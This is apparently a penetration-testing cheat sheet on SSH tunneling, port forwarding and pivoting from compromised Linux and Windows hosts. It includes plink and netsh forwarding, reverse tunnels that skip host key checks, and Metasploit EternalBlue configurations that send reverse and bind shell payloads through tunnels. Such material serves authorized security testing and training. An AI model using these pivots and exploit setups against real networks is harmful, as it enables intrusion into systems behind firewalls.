# SSH tunneling

# - [Linux forwarding](#SSHtunneling-Linuxforwarding) - [SSH Local Port Forwarding](#SSHtunneling-SSHLocalPortForwarding) - [SSH Remote Port Forwarding](#SSHtunneling-SSHRemotePortForwarding) - [The below image helps to visualise the parts that make up the connection string:](#SSHtunneling-Thebelowimagehelpstovisualisethepartsthatmakeuptheconnectionstring:) - [Notes](#SSHtunneling-Notes) - [SSH Dynamic Port Forwarding](#SSHtunneling-SSHDynamicPortForwarding) - [SSH Reverse Dynamic Port Forwarding (\*new\*)](#SSHtunneling-SSHReverseDynamicPortForwarding(*new*)) - [Windows forwarding](#SSHtunneling-Windowsforwarding) - [NetSH](#SSHtunneling-NetSH) - [Requirements](#SSHtunneling-Requirements) - [Plink](#SSHtunneling-Plink) - [Tips](#SSHtunneling-Tips) - [SSH Tunnels, within Tunnels, within Tunnels](#SSHtunneling-SSHTunnels,withinTunnels,withinTunnels) - [Exploit callbacks using -R (reverse\_tcp)](#SSHtunneling-Exploitcallbacksusing-R(reverse_tcp)) - [Throwing exploits through SSH tunneling (bind\_tcp)](#SSHtunneling-ThrowingexploitsthroughSSHtunneling(bind_tcp)) - [Start port forwarding over an existing SSH connection instead of creating a new one](#SSHtunneling-StartportforwardingoveranexistingSSHconnectioninsteadofcreatinganewone) - [Multihopping SSH + Tor](#SSHtunneling-MultihoppingSSH+Tor) - [SSH over an HTTP proxy](#SSHtunneling-SSHoveranHTTPproxy) - [Corkscrew](#SSHtunneling-Corkscrew) - [References](#SSHtunneling-References) Linux forwarding

### SSH Local Port Forwarding

Scenario:  
After enumerating the compromised Linux client, we discover that in addition to being connected to the current network (10.11.0.x), it has another network interface that seems to be connected to a different network (192.168.1.x). In this internal subnet, we identify a Windows Server 2016 machine that has network shares available.

```
ssh -N -L [bind_address:]port:host:hostport [username@address]
sudo ssh -N -L 0.0.0.0:445:192.168.1.110:445 student@10.11.0.128
```

Access remote SMB at 192.168.1.110:445:

```
smbclient -L 127.0.0.1 -U Administrator
```

The below image helps to visualise the parts that make up the connection string:

![](a6110c0d5603dd5794db1e9f68e7c513b81d69bab726a051cd094361e1dc7aa4)

(Original source: https://unix.stackexchange.com/questions/115897/whats-ssh-port-forwarding-and-whats-the-difference-between-ssh-local-and-remot)

### SSH Remote Port Forwarding

Scenario: Got access to a non-root shell on a Linux client on the internal network. On this compromised machine, we discover that a MySQL server is running on TCP port 3306. Unlike the previous scenario, the firewall is blocking inbound TCP port 22 (SSH) connections, so we can’t SSH into this server from our Internet-connected Kali machine.  
We can, however, SSH from this server out to our Kali attacking machine, since outbound TCP port 22 is allowed through the firewall. We can leverage SSH remote port forwarding (invoked with ssh -R) to open a port on our Kali machine that forwards traffic to the MySQL port (TCP 3306).

Template:

```
ssh -f -N -R [bind_address:]port:host:hostport [username@address] -o "UserKnownHostsFile=/dev/null" -o "StrictHostKeyChecking=no"
```

Example:

```
ssh -f -N -R 2222:127.0.0.1:22 -R 13306:127.0.0.1:3306 -o "UserKnownHostsFile=/dev/null" -o "StrictHostKeyChecking=no" -i /tmp/keys/id_rsa kali@10.11.0.4
```

##### The below image helps to visualise the parts that make up the connection string:

![](4d17f58db89a1cb12fe8599b54c6ca67d9273b4dde6e747b7f970c5f308367d5)

(Original source: <https://unix.stackexchange.com/questions/115897/whats-ssh-port-forwarding-and-whats-the-difference-between-ssh-local-and-remot>)

##### Notes

ssh will ask for known hosts interactive and prompt host key check. Add:

```
-o "UserKnownHostsFile=/dev/null" -o "StrictHostKeyChecking=no"
```

ssh might need password interactively  
- generate ssh key pair and allow public auth  
- put constraints in authorized\_keys

```
from="10.10.10.1", command="echo 'This can only be used for port forwarding'", no-agent-forwarding, no-X11-forwarding,no-pty ssh-rsa AAAAB3Nz......... root@kali
```

### SSH Dynamic Port Forwarding

```
ssh -N -D <address to bind to>:<port to bind to> <username>@<SSH server address>
sudo ssh -N -D 127.0.0.1:8080 student@10.11.0.128
```

Proxychains configuration

```
cat /etc/proxychains.conf
socks4 127.0.0.1 8080
# Run cmd through proxychains
sudo proxychains nmap --top-ports=20 -sT -Pn 192.168.1.110
```

### SSH Reverse Dynamic Port Forwarding (\*new\*)

The only difference from remote forwarding is the \*\*-R 1080\*\* which creates a \*\*REVERSE SOCKS\*\* proxy on kali host

```
ssh -f -N -R 1080 -o "UserKnownHostsFile=/dev/null" -o "StrictHostKeyChecking=no" -i /tmp/keys/id_rsa root@kali
```

# Windows forwarding

### NetSH

```
# Show rules
netsh interface portproxy show all

# Add portproxy rule
netsh interface portproxy add v4tov4 listenport=4455 listenaddress=10.11.0.22 connectport=445 connectaddress=192.168.1.110

# Add inbound firewall rule
netsh advfirewall firewall add rule name="forward_port_rule" protocol=TCP dir=in localip=10.11.0.22 localport=4455 action=allow

# Registry key holding these rules
reg query hklm\system\currentcontrolset\services\portproxy /s

# Delete rule
netsh interface portproxy delete v4tov4 listenport=4455
```

##### Requirements

- SYSTEM privs required
- IP Helper service running
- IPv6 support must be enabled for the interface we want to use

### Plink

Scenario:

During the enumeration and information gathering process, we discover a MySQL service running on TCP port 3306.We can use plink.exe to connect via SSH (-ssh) to our Kali machine (10.11.0.4) as the kali user (-l kali) with a password of “ilak” (-pw ilak) to create a remote port forward (-R) of port 1234 (10.11.0.4:1234) to the MySQL port on the Windows target (127.0.0.1:3306) with the following command

```
plink.exe -ssh -l kali -pw ilak -R 10.11.0.4:1234:127.0.0.1:3306 10.11.0.4

# If interaction is needed (e.g. to store key in cache):
cmd.exe /c echo y | plink.exe -ssh -l kali -pw ilak -R 10.11.0.4:1234:127.0.0.1:3306 10.11.0.4

# Attacker:
sudo nmap -sS -sV 127.0.0.1 -p 1234
```

# Tips

### SSH Tunnels, within Tunnels, within Tunnels

```
ssh -J nemo@192.168.1.220:22,nemo@192.168.1.221:22,nemo@192.168.1.222:22,nemo@192.168.1.223:22 nemo@192.168.1.230
 
ssh -J 192.168.1.220,192.168.1.221,192.168.1.222,192.168.1.223 nemo@192.168.1.230
```

### Exploit callbacks using -R (reverse\_tcp)

```
ssh -p 22 nemo@192.168.1.220 -L 4450:192.168.1.240:445 -L 135:192.168.1.240:135 -R 192.168.1.220:443:127.0.0.1:4430
```

Metasploit

```
use windows/smb/ms17_010_eternalblue
set rport 4450
set rhost 127.0.0.1

set payload windows/x64/shell/reverse_tcp
set rport 443
set rhost 192.168.1.220
set DisablePayloadHandler true
```

### Throwing exploits through SSH tunneling (bind\_tcp)

```
ssh -p 22 nemo@192.168.1.220 -L 4450:192.168.1.240:445 -L 135:192.168.1.240:135 -L 4646:192.168.1.240:49188
```

Metasploit:

```
use windows/smb/ms17_010_eternalblue
set rport 4450
set rhost 127.0.0.1

set payload windows/x64/shell_bind_tcp
set lport 49188
set rhost 127.0.0.1
set DisablePayloadHandler true

# Payload handler
use exploit/multi/handler
set payload windows/x64/shell_bind_tcp
set lport 4646
set rhost 127.0.0.1
```

### Start port forwarding over an existing SSH connection instead of creating a new one

This tip is for when you have an existing SSH session running but forgot to start port forwarding over the connection. Typically, people would close the connection and create a new one. However there is an alternative.

On your existing connection, simply type `<enter>~C` to bring up a console with your *local* SSH client (not the server). The provided console accepts a few of the `ssh` commands options, including `-R`, `-L`.

So, for example, if I wanted to suddenly access some service running on port 4321 on my local machine from the server, I could type `<enter>~C-R 1234:localhost:4321<enter>` and I would immediately have access to that resource from the server on `localhost:4321` (that's the server's `localhost`).

`~` (tilde) is the SSH's default [`EscapeChar`](http://unixhelp.ed.ac.uk/CGI/man-cgi?ssh_config). You press `<enter>` first to clear the buffer, the `~` escape char and any one of a number of options.

For example, the full list of options that the client of my version of OpenSSH supports is (gotten with `<enter>~?`):

```
Supported escape sequences:
  ~.  - terminate connection (and any multiplexed sessions)
  ~B  - send a BREAK to the remote system
  ~C  - open a command line
  ~R  - Request rekey (SSH protocol 2 only)
  ~^Z - suspend ssh
  ~#  - list forwarded connections
  ~&  - background ssh (when waiting for connections to terminate)
  ~?  - this message
  ~~  - send the escape character by typing it twice
```

### Multihopping SSH + Tor

Point TOR to 8080

```
ssh -t -t -v -L 8080:localhost:9932 root@demo.stationx.net ssh -t -D 9932 root@demo2.stationx.net
```

### SSH over an HTTP proxy

Sometimes you can't get your SSH out of a network directly, but there's an open HTTP proxy you can use.

```
# Most distros (Netcat)
ssh USER@SSH_SERVER -o "ProxyCommand=nc -X connect -x PROXYHOST:PROXYPORT %h %p"

# Red Hat / CentOS (Ncat)
ssh USER@SSH_SERVER -o "ProxyCommand=nc %h %p --proxy PROXYHOST:PROXYPORT --proxy-type=http"
```

##### Corkscrew

Another tool that allows a SSH tunnel over HTTP and can be used with a web proxy that **requires credentials** - <https://github.com/bryanpkc/corkscrew>

**Installation**

```
sudo apt install build-essential autoconf
git clone https://github.com/bryanpkc/corkscrew.git
cd corkscrew
autoreconf --install
./configure
make
sudo make install
```

**Configuration**

- `~/.ssh/config`

```
Host <my.ssh.server>
    ProxyCommand corkscrew <my.companies.proxy> <proxy.port> %h %p ~/corkscrew-auth
```

- `~/.corkscrew-auth`

```
<proxies.username>:<proxies.password>
```

**Usage**

```
ssh <remote.user>@<my.ssh.server> -p <port>
```

Reference: <https://unix.stackexchange.com/a/451757>

# References

<https://posts.specterops.io/offensive-security-guide-to-ssh-tunnels-and-proxies-b525cbd4d4c6>

<https://cph.opsdisk.com/> - Greatly recommended short book